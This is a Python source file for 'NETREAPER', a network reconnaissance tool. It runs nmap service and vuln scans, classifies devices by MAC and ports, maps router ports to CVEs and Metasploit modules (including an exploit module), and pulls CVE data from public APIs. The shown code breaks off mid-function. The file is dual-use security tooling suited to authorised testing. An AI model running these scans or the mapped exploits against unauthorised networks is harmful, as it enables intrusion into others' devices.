#!/usr/bin/env python3
"""
NETREAPER v5.2 — Advanced Network Scanner
Smart Nmap (live progress) + Smart MSF (feedback loop, 2 phases) +
Smart Vuln KB + 4 CVE APIs + Device Detection + Single Global Progress Bar

Fixes integrados:
  · self.scanner.scan_results en smart_run PASO 5 (AttributeError)
  · hasattr(module,'check') en vez de module.check_supported (AttributeError)
  · Nmap vía subprocess con progreso en tiempo real (fix del hang/loop)
  · Validación de IP (detecta 198.x.x.x público vs 192.168.x.x)
  · try/except por módulo: un fallo no tumba el flujo
"""

import socket
import concurrent.futures
import threading
import time
import os
import re
import sys
import subprocess
import shlex
import secrets
import tempfile
import queue
import shutil
import xml.etree.ElementTree as ET
import requests
import pandas as pd
import nmap
import psutil
from scapy.all import sniff, IP, TCP, UDP, ICMP, ARP, Ether, srp
from pymetasploit3.msfrpc import MsfRpcClient


# ======================================================================
# BANNER
# ======================================================================

BANNER = r"""
  ███╗   ██╗███████╗████████╗██████╗ ███████╗ █████╗ ██████╗ ███████╗██████╗
  ████╗  ██║██╔════╝╚══██╔══╝██╔══██╗██╔════╝██╔══██╗██╔══██╗██╔════╝██╔══██╗
  ██╔██╗ ██║█████╗     ██║   ██████╔╝█████╗  ███████║██████╔╝█████╗  ██████╔╝
  ██║╚██╗██║██╔══╝     ██║   ██╔══██╗██╔══╝  ██╔══██║██╔═══╝ ██╔══╝  ██╔══██╗
  ██║ ╚████║███████╗   ██║   ██║  ██║███████╗██║  ██║██║     ███████╗██║  ██║
  ╚═╝  ╚═══╝╚══════╝   ╚═╝   ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝     ╚══════╝╚═╝  ╚═╝
         ⚡ Advanced Network Recon · Exploitation · CVE Intelligence ⚡
              [ 🐕 Watchdog ]   [ 👁 Device Detector ]   [ 📊 Global Bar ]
"""


def print_banner():
    print(BANNER)
    print("  ┌─────────────────────────────────────────────────────────────────────┐")
    print("  │  NETREAPER v5.2 — Smart Nmap + MSF + Smart Vuln KB + 4 CVE APIs     │")
    print("  │  Single Global Progress Bar · Feedback-Loop Exploitation            │")
    print("  └─────────────────────────────────────────────────────────────────────┘")


# ======================================================================
# GLOBAL PROGRESS BAR — thread-safe, ÚNICA, sin duplicados
# ======================================================================

class GlobalProgress:
    SPINNER = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"
    FILLED, EMPTY = "█", "░"

    def __init__(self, width: int = 42):
        self.width = width
        self._lock = threading.RLock()
        self._phase_name = "idle"
        self._phase_weight = 0.0
        self._phase_progress = 0.0
        self._done_before = 0.0
        self._suffix = ""
        self._spin = 0
        self._start = time.time()
        self._last_update = 0.0
        self.tty = sys.stdout.isatty()
        try:
            self.term_w = max(60, shutil.get_terminal_size((110, 24)).columns - 1)
        except Exception:
            self.term_w = 109
        self._bar_on_screen = False

    def enter_phase(self, name: str, weight: float):
        with self._lock:
            self._clear_bar_line()
            self._done_before += self._phase_weight
            self._phase_name = name
            self._phase_weight = weight
            self._phase_progress = 0.0
            self._suffix = ""
            self._redraw(force=True)

    def set_phase_progress(self, pct: float, suffix: str = ""):
        with self._lock:
            self._phase_progress = max(0.0, min(100.0, pct))
            self._suffix = suffix
            self._redraw()

    def tick(self):
        with self._lock:
            self._redraw(force=False)

    def log(self, msg: str = ""):
        with self._lock:
            self._clear_bar_line()
            sys.stdout.write(msg + "\n")
            sys.stdout.flush()

    def clear_bar(self):
        with self._lock:
            self._clear_bar_line()

    def finish(self):
        with self._lock:
            self._clear_bar_line()
            self._done_before = 100.0
            self._phase_progress = 100.0
            self._phase_weight = 0.0
            self._suffix = "COMPLETE"
            self._redraw(force=True)
            sys.stdout.write("\n")
            sys.stdout.flush()
            self._bar_on_screen = False

    def total_percent(self) -> float:
        if self._phase_weight <= 0:
            return min(100.0, self._done_before)
        return min(100.0, self._done_before
                   + self._phase_weight * self._phase_progress / 100.0)

    def _clear_bar_line(self):
        if self._bar_on_screen:
            sys.stdout.write("\r" + " " * self.term_w + "\r")
            sys.stdout.flush()
            self._bar_on_screen = False

    def _redraw(self, force=False):
        now = time.time()
        if not force and (now - self._last_update) < 0.10:
            return
        self._last_update = now
        total_pct = self.total_percent()
        filled = int(self.width * total_pct / 100)
        bar = self.FILLED * filled + self.EMPTY * (self.width - filled)
        spin = self.SPINNER[self._spin % len(self.SPINNER)]
        self._spin += 1
        head = (f"  {spin} NETREAPER [{bar}] {total_pct:5.1f}%  "
                f"{self._fmt(now - self._start)}")
        tail = (f"  │ {self._phase_name} "
                f"({self._phase_progress:5.1f}% · w={self._phase_weight:.0f}%)")
        if self._suffix:
            tail += f" · {self._suffix}"
        room = self.term_w - len(head) - 1
        line = head + (tail[:room] if room > 0 else "")
        if self.tty:
            sys.stdout.write("\r" + line + "\033[K")
        else:
            sys.stdout.write("\r" + line.ljust(self.term_w)[:self.term_w])
        sys.stdout.flush()
        self._bar_on_screen = True

    @staticmethod
    def _fmt(s):
        s = max(0, int(s)); m, s = divmod(s, 60); h, m = divmod(m, 60)
        return f"{h}:{m:02d}:{s:02d}" if h else f"{m}:{s:02d}"


GP = GlobalProgress(width=42)


# ======================================================================
# UTILITIES
# ======================================================================

def _header(title):
    line = "=" * 72
    GP.log(f"\n{line}\n  {title}\n{line}")


def _infer_service(port, name):
    if name and name not in ("unknown", "tcpwrapped", ""):
        return name
    common = {
        21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns",
        80: "http", 110: "pop3", 143: "imap", 443: "https",
        139: "smb", 445: "smb", 3306: "mysql", 1433: "mssql",
        3389: "rdp", 5432: "postgresql", 5900: "vnc", 6379: "redis",
        161: "snmp", 8000: "http", 8080: "http", 8443: "https",
        7547: "cwmp", 49152: "upnp", 49153: "upnp",
    }
    return common.get(port, "")


def _extract_cves(text):
    if not text:
        return set()
    return {
        f"CVE-{m.group(1)}-{m.group(2)}"
        for m in re.finditer(r"CVE[-_]?(\d{4})[-_](\d+)", str(text), re.IGNORECASE)
    }


def _short_cve(cve):
    return cve.replace("CVE-", "").replace("cve-", "")


SERVICE_MODULE_MAP = {
    "http":       "auxiliary/scanner/http/http_version",
    "https":      "auxiliary/scanner/http/http_version",
    "ftp":        "auxiliary/scanner/ftp/ftp_version",
    "ssh":        "auxiliary/scanner/ssh/ssh_version",
    "smb":        "auxiliary/scanner/smb/smb_version",
    "telnet":     "auxiliary/scanner/telnet/telnet_version",
    "smtp":       "auxiliary/scanner/smtp/smtp_version",
    "pop3":       "auxiliary/scanner/pop3/pop3_version",
    "imap":       "auxiliary/scanner/imap/imap_version",
    "mysql":      "auxiliary/scanner/mysql/mysql_version",
    "mssql":      "auxiliary/scanner/mssql/mssql_ping",
    "postgresql": "auxiliary/scanner/postgres/postgres_version",
    "vnc":        "auxiliary/scanner/vnc/vnc_none_auth",
    "rdp":        "auxiliary/scanner/rdp/rdp_scanner",
    "snmp":       "auxiliary/scanner/snmp/snmp_enum",
    "cwmp":       "auxiliary/scanner/http/cctv_dvr_login_scanner",
    "upnp":       "auxiliary/scanner/upnp/upnp_info",
}

SAFE_AUXILIARY_CATEGORIES = ("scanner", "gather")

PORT_MODULE_MAP = {
    7547: [
        "auxiliary/scanner/http/cctv_dvr_login_scanner",
    ],
    8080: [
        "auxiliary/scanner/http/http_traversal",
        "auxiliary/scanner/http/http_login",
    ],
    49152: ["auxiliary/scanner/upnp/upnp_info"],
    49153: ["auxiliary/scanner/upnp/upnp_info"],
    22:    ["auxiliary/scanner/ssh/ssh_version"],
    21:    ["auxiliary/scanner/ftp/anonymous"],
    445:   ["auxiliary/scanner/smb/smb_version"],
    3389:  ["auxiliary/scanner/rdp/rdp_scanner"],
    3306:  ["auxiliary/scanner/mysql/mysql_version"],
    161:   ["auxiliary/scanner/snmp/snmp_enum"],
}


# ======================================================================
# VULN KNOWLEDGE BASE
# ======================================================================

class VulnKnowledgeBase:
    PORT_VULNS = {
        7547: [
            {
                "cve": "CVE-2014-2321",
                "title": "TR-069 CWMP Command Injection (Zyxel/generic)",
                "severity": "CRITICAL", "cvss": 10.0,
                "description": "TR-069 CWMP service exposed on port 7547. Multiple "
                               "vendors ship routers with command injection in CPE WAN "
                               "Management Protocol.",
                "msf_module": "exploit/linux/http/multi_ncc_ping_exec",
                "confidence": 90,
            },
            {
                "cve": "CVE-2017-18368",
                "title": "TR-069 ACS Command Injection (generic)",
                "severity": "HIGH", "cvss": 8.1,
                "description": "CPE devices using TR-069 without proper authentication "
                               "allow RCE via crafted Inform messages.",
                "confidence": 75,
            },
        ],
        8080: [
            {
                "cve": "CVE-2021-35063",
                "title": "micro_httpd Directory Traversal",
                "severity": "MEDIUM", "cvss": 5.3,
                "description": "micro_httpd on ISP routers allows directory traversal.",
                "msf_module": "auxiliary/scanner/http/http_traversal",
                "product_match": "micro_httpd",
                "confidence": 70,
            },
        ],
        53: [
            {
                "cve": "CVE-2017-14491",
                "title": "dnsmasq Heap Overflow (DNS)",
                "severity": "CRITICAL", "cvss": 9.8,
                "description": "dnsmasq before 2.78 vulnerable to heap-based buffer "
                               "overflow in DNS responses.",
                "product_match": "dnsmasq",
                "confidence": 60,
            },
        ],
        49152: [
            {
                "cve": "GENERIC-UPNP",
                "title": "UPnP Service Exposed on High Port",
                "severity": "HIGH", "cvss": 7.5,
                "description": "Ports 49152-49154 commonly host UPnP on consumer "
                               "routers (CallStranger CVE-2020-12695, Misfortune "
                               "Cookie CVE-2014-9222).",
                "confidence": 65,
            },
        ],
    }

    PRODUCT_VULNS = {
        "dnsmasq": [
            {
                "cve": "CVE-2017-14491",
                "title": "dnsmasq Heap Overflow",
                "severity": "CRITICAL", "cvss": 9.8,
                "version_range": ("2.0", "2.77"),
                "confidence": 80,
            },
        ],
        "micro_httpd": [
            {
                "cve": "CVE-2021-35063",
                "title": "micro_httpd Directory Traversal (ISP router)",
                "severity": "MEDIUM", "cvss": 5.3,
                "msf_module": "auxiliary/scanner/http/http_traversal",
                "confidence": 70,
            },
        ],
        "upnp": [
            {
                "cve": "CVE-2020-12695",
                "title": "UPnP CallStranger",
                "severity": "HIGH", "cvss": 7.5,
                "confidence": 60,
            },
            {
                "cve": "CVE-2014-9222",
                "title": "UPnP Misfortune Cookie (RomPager)",
                "severity": "CRITICAL", "cvss": 10.0,
                "confidence": 55,
            },
        ],
    }

    DEVICE_PORT_SIGNATURES = [
        {
            "name": "ISP Router / Gateway",
            "ports": {7547, 8080},
            "any_of": [53, 80, 443],
            "confidence": 95,
            "device_class": "router/gateway",
            "type": "network",
        },
        {
            "name": "Consumer Router",
            "ports": {53, 80},
            "any_of": [443, 8080, 8443, 7547, 49152, 49153],
            "confidence": 80,
            "device_class": "router/gateway",
            "type": "network",
        },
    ]

    @staticmethod
    def _version_in_range(version_str, ver_range):
        if not version_str or not ver_range:
            return False
        try:
            def parse(v):
                return tuple(int(x) for x in re.findall(r'\d+', v)[:4])
            ver = parse(version_str)
            lo = parse(ver_range[0])
            hi = parse(ver_range[1])
            return lo <= ver <= hi
        except Exception:
            return False

    @classmethod
    def analyze(cls, open_ports, scan_results):
        findings = []
        ports_set = set(open_ports)

        products = {}
        for r in scan_results:
            if r.get("status") in ("OPEN (Nmap)", "OPEN"):
                port = r.get("port")
                prod = (r.get("product") or "").lower()
                svc = (r.get("service") or "").lower()
                ver = r.get("version") or ""
                if port:
                    products[port] = (prod or svc, ver)

        for port, vulns in cls.PORT_VULNS.items():
            if port not in ports_set:
                continue
            prod, ver = products.get(port, ("", ""))
            for v in vulns:
                req_prod = v.get("product_match")
                conf = v.get("confidence", 50)
                if req_prod and req_prod.lower() not in prod:
                    conf = max(20, conf - 30)
                findings.append({
                    "port": port, "cve": v["cve"], "title": v["title"],
                    "severity": v.get("severity", "UNKNOWN"),
                    "cvss": v.get("cvss"),
                    "description": v.get("description", ""),
                    "msf_module": v.get("msf_module"),
                    "confidence": conf, "source": "vuln_kb_port",
                })

        for port, (prod, ver) in products.items():
            if not prod:
                continue
            for prod_key, vulns in cls.PRODUCT_VULNS.items():
                if prod_key.lower() not in prod:
                    continue
                for v in vulns:
                    ver_range = v.get("version_range")
                    if ver_range and not cls._version_in_range(ver, ver_range):
                        continue
                    if any(f["port"] == port and f["cve"] == v["cve"] for f in findings):
                        continue
                    findings.append({
                        "port": port, "cve": v["cve"], "title": v["title"],
                        "severity": v.get("severity", "UNKNOWN"),
                        "cvss": v.get("cvss"),
                        "description": v.get("description", ""),
                        "msf_module": v.get("msf_module"),
                        "confidence": v.get("confidence", 50),
                        "source": "vuln_kb_product",
                    })

        device_guess = None
        for sig in cls.DEVICE_PORT_SIGNATURES:
            required = sig["ports"]
            optional = sig["any_of"]
            if required.issubset(ports_set) or \
               (len(required & ports_set) >= max(1, len(required) - 1) and
                any(p in ports_set for p in optional)):
                device_guess = sig
                break

        seen = set()
        unique = []
        for f in findings:
            key = (f["port"], f["cve"])
            if key not in seen:
                seen.add(key)
                unique.append(f)
        sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "UNKNOWN": 4}
        unique.sort(key=lambda x: (sev_order.get(x["severity"], 9), -x["confidence"]))
        return unique, device_guess


# ======================================================================
# SCAN WATCHDOG
# ======================================================================

class ScanWatchdog:
    def __init__(self):
        self.phases = []
        self.current = None

    def start(self, name, hard_timeout=None, expected_min_seconds=None):
        self.current = {
            "name": name, "start": time.time(),
            "expected_min": expected_min_seconds,
            "hard_timeout": hard_timeout,
            "warnings": [], "errors": [],
        }
        return self

    def check(self):
        if not self.current:
            return
        elapsed = time.time() - self.current["start"]
        if self.current["hard_timeout"] and elapsed > self.current["hard_timeout"]:
            raise TimeoutError(
                f"Phase '{self.current['name']}' exceeded "
                f"{self.current['hard_timeout']}s (elapsed {elapsed:.1f}s)")

    def warn(self, msg):
        if self.current:
            self.current["warnings"].append(msg)

    def error(self, msg):
        if self.current:
            self.current["errors"].append(msg)

    def finish(self):
        if not self.current:
            return
        elapsed = time.time() - self.current["start"]
        expected = self.current.get("expected_min")
        verdict = "OK"
        if expected and elapsed < expected:
            verdict = "SUSPICIOUS (too fast)"
        elif self.current["warnings"]:
            verdict = "WARNINGS"
        self.current["elapsed"] = elapsed
        self.current["verdict"] = verdict
        self.phases.append(self.current)
        self.current = None
        return elapsed

    def summary(self):
        if not self.phases:
            return
        GP.log(f"\n  🐕 [Watchdog] Phase timings:")
        for p in self.phases:
            wc, ec = len(p["warnings"]), len(p["errors"])
            flags = ""
            if wc: flags += f" ({wc} warning{'s' if wc > 1 else ''})"
            if ec: flags += f" ({ec} error{'s' if ec > 1 else ''})"
            GP.log(f"     · {p['name']:<40} {p['elapsed']:>7.1f}s  {p.get('verdict','')}{flags}")


# ======================================================================
# DEVICE DETECTOR
# ======================================================================

class DeviceDetector:
    MOBILE_OUIS = {
        "B40F3B", "F4F5D8", "9C35EB", "001A11", "A4B197", "A8F7E0",
        "E02F6D", "E8B2AC", "A81B6A", "88C9E8", "F8A45F", "7C2EBE",
        "B0E235", "64CC2E", "64B0A6", "F8DB88", "001D0F", "B072BF",
        "38F73D", "3C2DB7", "8C79F5", "A47733", "2CBA7F", "B853AC",
        "A0CC2B", "C0E434", "7C04D0", "BC4434", "A8E2C3", "D4883F",
        "50A009", "28395E", "E41218", "AC5F3E", "907841", "D8B3B3",
        "B4E62D", "948BC1", "5C5015", "F4939F", "A4D931", "5419C8",
    }
    IOT_OUIS = {
        "B827EB", "DC9FDB", "2C3033", "001788", "EC1F72", "18B430",
        "30AEA4", "7052C5", "38D269", "00155D", "6045CB", "44650D",
        "D073D5", "788A20", "50C7BF", "B47C9C", "E8A0CD", "546009",
    }

    @staticmethod
    def get_mac_address(target_ip):
        try:
            if os.name != "nt":
                r = subprocess.run(["ip", "neigh", "show", target_ip],
                                   capture_output=True, timeout=5)
                m = re.search(r"lladdr\s+([0-9A-Fa-f:]{17})",
                              r.stdout.decode(errors="ignore"))
                if m:
                    return m.group(1).upper()
                subprocess.run(["ping", "-c", "2", "-W", "1", target_ip],
                               capture_output=True, timeout=5)
                time.sleep(0.5)
                r = subprocess.run(["ip", "neigh", "show", target_ip],
                                   capture_output=True, timeout=5)
                m = re.search(r"lladdr\s+([0-9A-Fa-f:]{17})",
                              r.stdout.decode(errors="ignore"))
                if m:
                    return m.group(1).upper()
        except Exception:
            pass
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip),
                         timeout=2, verbose=0)
            if ans:
                return ans[0][1].hwsrc.upper()
        except Exception:
            pass
        return None

    @staticmethod
    def resolve_hostname(target_ip):
        try:
            hostname = socket.gethostbyaddr(target_ip)
            return hostname[0] if hostname and hostname[0] else None
        except (socket.herror, socket.gaierror):
            return None

    @staticmethod
    def classify_device(mac, scan_results, os_info=None, target_ip=None,
                        open_ports=None):
        result = {"type": "unknown", "confidence": 0}
        oui = ""
        if mac and len(mac) >= 8:
            oui = mac[:8].upper().replace(":", "").replace("-", "")
            result["mac"] = mac
            result["oui"] = oui
        else:
            result["mac"] = None
            result["oui"] = None

        if oui in DeviceDetector.MOBILE_OUIS:
            result.update(type="mobile", confidence=90, device_class="smartphone/tablet")
            return result
        if oui in DeviceDetector.IOT_OUIS:
            result.update(type="iot", confidence=85, device_class="iot_device")
            return result

        services = set()
        for r in scan_results:
            services.add((r.get("service") or "").lower())
            services.add((r.get("product") or "").lower())
        combined = " ".join(services)

        if any(k in combined for k in ("dnsmasq", "dhcp", "upnp", "mikrotik",
                                        "ubiquiti", "openwrt", "dd-wrt",
                                        "cwmp", "linksys", "netgear")):
            result.update(type="network", confidence=88, device_class="router/gateway")
            return result
        if any(k in combined for k in ("windows", "ubuntu", "debian", "centos",
                                        "macos", "linux", "iis", "apache",
                                        "nginx", "tomcat")):
            conf = max(70, (os_info or {}).get("confidence", 0))
            result.update(type="computer", confidence=min(conf, 95),
                          device_class="server/workstation")
            return result

        return result

    @staticmethod
    def print_device_info(device_info):
        if not device_info or device_info.get("type") == "unknown":
            GP.log("  ℹ️  Device type: UNKNOWN")
            return
        GP.log(f"  📱 Device Type: {device_info['type'].upper()} "
               f"({device_info.get('device_class', '')})")
        GP.log(f"     Confidence: {device_info.get('confidence', 0)}%")
        if device_info.get("mac"):
            GP.log(f"     MAC: {device_info['mac']}")
        if device_info.get("oui"):
            GP.log(f"     OUI: {device_info['oui']}")


# ======================================================================
# SMART NETWORK DIAGNOSTICS
# ======================================================================

class NetworkDiagnostics:
    COMMON_PORTS = [22, 53, 80, 443, 445, 3389, 8080, 8443, 21, 25]

    @staticmethod
    def run_all(target_ip):
        results = {}
        steps = 8
        per = 100.0 / steps

        try:
            r = subprocess.run(["nmap", "--version"], capture_output=True, timeout=5)
            results["nmap_binary"] = (r.returncode == 0)
        except Exception:
            results["nmap_binary"] = False
        GP.set_phase_progress(1 * per, "nmap binary")

        try:
            nm = nmap.PortScanner()
            nm.nmap_version()
            results["python_nmap"] = True
        except Exception:
            results["python_nmap"] = False
        GP.set_phase_progress(2 * per, "python-nmap")

        ping_ok = False
        try:
            cmd = (["ping", "-n", "2", "-w", "2000", target_ip] if os.name == "nt"
                   else ["ping", "-c", "2", "-W", "2", target_ip])
            r = subprocess.run(cmd, capture_output=True, timeout=10)
            ping_ok = r.returncode == 0
        except Exception:
            pass
        results["ping"] = ping_ok
        GP.set_phase_progress(3 * per, "ICMP ping")

        arp_ok = False
        try:
            r = subprocess.run(["ip", "neigh", "show", target_ip],
                               capture_output=True, timeout=5)
            out = r.stdout.decode(errors="ignore")
            arp_ok = any(k in out for k in ("lladdr", "REACHABLE", "STALE", "DELAY"))
        except Exception:
            pass
        results["arp"] = arp_ok
        GP.set_phase_progress(4 * per, "ARP cache")

        probe = {}
        for i, p in enumerate(NetworkDiagnostics.COMMON_PORTS):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1.0)
                rc = s.connect_ex((target_ip, p))
                s.close()
                if rc == 0:
                    probe[p] = "OPEN"
            except Exception:
                pass
            GP.set_phase_progress((4 + (i + 1) / len(NetworkDiagnostics.COMMON_PORTS)) * per,
                                  f"TCP probe {p}")
        results["tcp_probe"] = probe
        GP.set_phase_progress(6 * per, "interfaces")

        mac = DeviceDetector.get_mac_address(target_ip)
        if mac:
            oui = mac[:8].upper().replace(":", "").replace("-", "")
            if oui in DeviceDetector.MOBILE_OUIS:
                results["device_type"] = "mobile"
            elif oui in DeviceDetector.IOT_OUIS:
                results["device_type"] = "iot"
            else:
                results["device_type"] = "unknown"
            results["mac"] = mac
            results["oui"] = oui
        else:
            results["mac"] = None
        GP.set_phase_progress(7 * per, "MAC vendor")

        hostname = DeviceDetector.resolve_hostname(target_ip)
        if hostname:
            results["hostname"] = hostname

        own = {a.address for name, addrs in psutil.net_if_addrs().items()
               for a in addrs if a.family == socket.AF_INET}
        results["self_scan"] = target_ip in own
        GP.set_phase_progress(100.0, "done")
        return results


# ======================================================================
# SMART NMAP PORT SCANNER (subprocess con progreso en vivo)
# ======================================================================

class SmartNmapPortScanner:
    def __init__(self, target_ip, verbose=True, watchdog=None):
        self.target_ip = target_ip
        self.verbose = verbose
        self.watchdog = watchdog

    @staticmethod
    def _is_root():
        if os.name == "nt":
            return True
        try:
            return os.geteuid() == 0
        except AttributeError:
            return True

    def _run_nmap_with_progress(self, args, phase_label):
        """Ejecuta nmap vía subprocess con progreso en tiempo real.
        Devuelve (xml_tree, elapsed). Nunca se cuelga: hay timeout en el reader."""
        xml_path = os.path.join(tempfile.gettempdir(),
                                f"netreaper_{os.getpid()}_{secrets.token_hex(4)}.xml")
        full_args = f"{args} -v --stats-every 3s -oX {xml_path}"
        cmd = ["nmap"] + shlex.split(full_args) + [self.target_ip]

        if self.verbose:
            GP.log(f"     Args: {' '.join(cmd[1:])}")

        t0 = time.time()
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                    stderr=subprocess.STDOUT, text=True, bufsize=1)
        except Exception as e:
            GP.log(f"  ❌ Error launching nmap: {e}")
            return None, 0.0

        q = queue.Queue()

        def _reader():
            try:
                for line in proc.stdout:
                    q.put(line.rstrip("\n"))
            finally:
                q.put(None)

        threading.Thread(target=_reader, daemon=True).start()

        while True:
            try:
                line = q.get(timeout=0.5)
            except queue.Empty:
                GP.tick()
                if proc.poll() is not None:
                    break
                if self.watchdog:
                    try:
                        self.watchdog.check()
                    except TimeoutError:
                        proc.terminate()
                        try:
                            os.remove(xml_path)
                        except OSError:
                            pass
                        raise
                continue
            if line is None:
                break

            m = re.search(r'([\d.]+)%\s*done', line)
            if m:
                pct = float(m.group(1))
                GP.set_phase_progress(pct, f"⟳ {phase_label} · {pct:.0f}%")

            if "Discovered open port" in line and self.verbose:
                GP.log(f"     🔓 {line.strip()}")

        rc = proc.wait()
        elapsed = time.time() - t0

        if rc != 0:
            GP.log(f"  ❌ Nmap exited with code {rc}")
            try:
                os.remove(xml_path)
            except OSError:
                pass
            return None, elapsed

        try:
            tree = ET.parse(xml_path)
            os.remove(xml_path)
            return tree, elapsed
        except Exception as e:
            GP.log(f"  ❌ Error parsing nmap XML: {e}")
            return None, elapsed

    def fast_discovery(self, port_range):
        start, end = port_range
        scan_type = "-sS" if self._is_root() else "-sT"
        args = f"{scan_type} -Pn -T4 --max-retries 1 -p {start}-{end}"
        if self.verbose:
            GP.log(f"  📡 Phase 1: Fast discovery ({end - start + 1} puertos)")

        tree, elapsed = self._run_nmap_with_progress(args, "discovery")
        if tree is None:
            return set()

        open_ports = set()
        root = tree.getroot()
        for port_el in root.iter("port"):
            portid = int(port_el.get("portid"))
            state = port_el.find("state")
            if state is not None and state.get("state") == "open":
                open_ports.add(portid)

        if self.verbose:
            GP.log(f"     → {len(open_ports)} open port(s) in {elapsed:.1f}s")
        return open_ports

    def service_detection(self, ports):
        if not ports:
            return {}, []
        ports_str = ",".join(str(p) for p in sorted(ports))
        os_flag = " -O --osscan-guess" if self._is_root() else ""
        args = f"-sV -Pn -p {ports_str}{os_flag} --script vuln"
        if self.verbose:
            GP.log(f"  🔬 Phase 2: Service + vuln detection on {len(ports)} port(s)")

        tree, elapsed = self._run_nmap_with_progress(args, "service+vuln")
        if tree is None:
            return {}, []

        results = {}
        os_matches = []
        root = tree.getroot()

        for host in root.findall("host"):
            for om in host.findall("./os/osmatch"):
                os_matches.append({
                    "name": om.get("name", ""),
                    "accuracy": om.get("accuracy", "0"),
                })
            for port_el in host.iter("port"):
                portid = int(port_el.get("portid"))
                state_el = port_el.find("state")
                svc_el = port_el.find("service")
                scripts = {}
                for script_el in port_el.findall("script"):
                    scripts[script_el.get("id")] = script_el.get("output", "")
                results[portid] = {
                    "port": portid,
                    "state": state_el.get("state", "unknown") if state_el is not None else "unknown",
                    "service": svc_el.get("name", "unknown") if svc_el is not None else "unknown",
                    "product": svc_el.get("product", "") if svc_el is not None else "",
                    "version": svc_el.get("version", "") if svc_el is not None else "",
                    "scripts": scripts,
                }

        if self.verbose:
            GP.log(f"     → completed in {elapsed:.1f}s")
        return results, os_matches


# ======================================================================
# CVE ENRICHER
# ======================================================================

class CVEEnricher:
    NVD_URL   = "https://services.nvd.nist.gov/rest/json/cves/2.0"
    CIRCL_URL = "https://cve.circl.lu/api/cve"
    MITRE_URL = "https://cveawg.mitre.org/api/cve"
    EPSS_URL  = "https://api.first.org/data/v1/epss"

    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "NETREAPER/5.2 (educational)",
            "Accept": "application/json",
        })

    def _fetch_nvd(self, cve):
        try:
            resp = self.session.get(self.NVD_URL, params={"cveId": cve}, timeout=15)
            if resp.status_code != 200:
                return {"error": f"HTTP {resp.status_code}"}
            data = resp.json()
            vulns = data.get("vulnerabilities") or []
            if not vulns:
                return None
            cve_data = vulns[0].get("cve", {})
            desc = next(
                (d["value"] for d in cve_data.get("descriptions", [])
                 if d.get("lang") == "en"), "")
            cvss = None
            metrics = cve_data.get("metrics", {})
            for key in ("cvssMetricV31", "cvssMetricV30", "cvssMetricV2"):
                if metrics.get(key):
                    cvss = metrics[key][0].get("cvssData", {}).get("baseScore")
                    if cvss is not None:
                        break
            if not desc and cvss is None:
                return None
            return {"source": "NVD", "cve": cve, "description": desc[:500],
                    "cvss": cvss, "published": cve_data.get("published")}
        except Exception as e:
            return {"error": str(e)}

    def _fetch_circl(self, cve):
        try:
            resp = self.session.get(f"{self.CIRCL_URL}/{cve}", timeout=15)
            if resp.status_code != 200:
                return {"error": f"HTTP {resp.status_code}"}
            data = resp.json()
            if not data or not isinstance(data, dict):
                return None
            summary = data.get("summary") or ""
            cvss = data.get("cvss")
            if not summary and cvss is None:
                return None
            return {"source": "CIRCL", "cve": cve, "description": summary[:500],
                    "cvss": cvss, "published": data.get("Published")}
        except Exception as e:
            return {"error": str(e)}

    def _fetch_mitre(self, cve):
        try:
            resp = self.session.get(f"{self.MITRE_URL}/{cve}", timeout=15)
            if resp.status_code != 200:
                return {"error": f"HTTP {resp.status_code}"}
            data = resp.json()
            meta = data.get("cveMetadata", {})
            state = meta.get("state", "")
            published = meta.get("datePublished", "")
            cna = data.get("containers", {}).get("cna", {})
            desc = next(
                (d["value"] for d in cna.get("descriptions", [])
                 if d.get("lang") == "en"), "")
            if not desc and not state:
                return None
            return {"source": "MITRE", "cve": cve, "description": desc[:500],
                    "state": state, "published": published}
        except Exception as e:
            return {"error": str(e)}

    def _fetch_epss(self, cve):
        try:
            resp = self.session.get(self.EPSS_URL, params={"cve": cve}, timeout=15)
            if resp.status_code != 200:
                return {"error": f"HTTP {resp.status_code}"}
            data = resp.json()
            items = data.get("data") or []
            if not items:
                return None
            item = items[0]
            return {"source": "EPSS", "cve": cve, "epss": item.get("epss"),
                    "percentile": item.get("percentile"),
                    "date": item.get("date")}
        except Exception as e:
            return {"error": str(e)}

    def enrich(self, cves):
        if not cves:
            return {}
        enriched = {cve: {} for cve in cves}
        with concurrent.futures.ThreadPoolExecutor(
            max_workers=min(len(cves) * 4, 20)) as ex:
            futures = {}
            for cve in cves:
                futures[ex.submit(self._fetch_nvd,   cve)] = (cve, "nvd")
                futures[ex.submit(self._fetch_circl, cve)] = (cve, "circl")
                futures[ex.submit(self._fetch_mitre, cve)] = (cve, "mitre")
                futures[ex.submit(self._fetch_epss,  cve)] = (cve, "epss")
            for fut in concurrent.futures.as_completed(futures):
                cve, key = futures[fut]
                try:
                    result = fut.result()
                    if result:
                        enriched[cve][key] = result
                except Exception:
                    pass
        return enriched

    @staticmethod
    def print_enrichment(enriched):
        if not enriched:
            GP.log("  → No CVEs to enrich.")
            return
        for cve, sources in sorted(enriched.items()):
            bar_len = 58 - len(cve)
            GP.log(f"\n  ┌─ {cve} {'─' * max(bar_len, 5)}")
            found_any = False
            errors = []
            for key in ("epss", "nvd", "circl", "mitre"):
                data = sources.get(key)
                if not data:
                    continue
                if "error" in data:
                    errors.append(f"{key.upper()}: {data['error']}")
                    continue
                found_any = True
                if key == "epss":
                    epss = data.get("epss")
                    pct = data.get("percentile")
                    if epss is not None:
                        try:
                            GP.log(f"  │ 🎯 EPSS : {float(epss):.4f} "
                                   f"(percentile {float(pct or 0):.4f})")
                        except (ValueError, TypeError):
                            GP.log(f"  │ 🎯 EPSS : {epss}")
                elif key == "mitre":
                    state = data.get("state", "?")
                    pub = (data.get("published") or "")[:10]
                    GP.log(f"  │ 🔒 MITRE: {state} | Published {pub}")
                else:
                    cvss = data.get("cvss")
                    desc = (data.get("description") or "").strip()
                    cvss_str = f"CVSS {cvss}" if cvss is not None else "no CVSS"
                    label = {"nvd": "NVD  ", "circl": "CIRCL"}[key]
                    GP.log(f"  │ 📚 {label}: {cvss_str}")
                    if desc:
                        for i in range(0, len(desc), 100):
                            GP.log(f"  │        {desc[i:i+100]}")
            if not found_any:
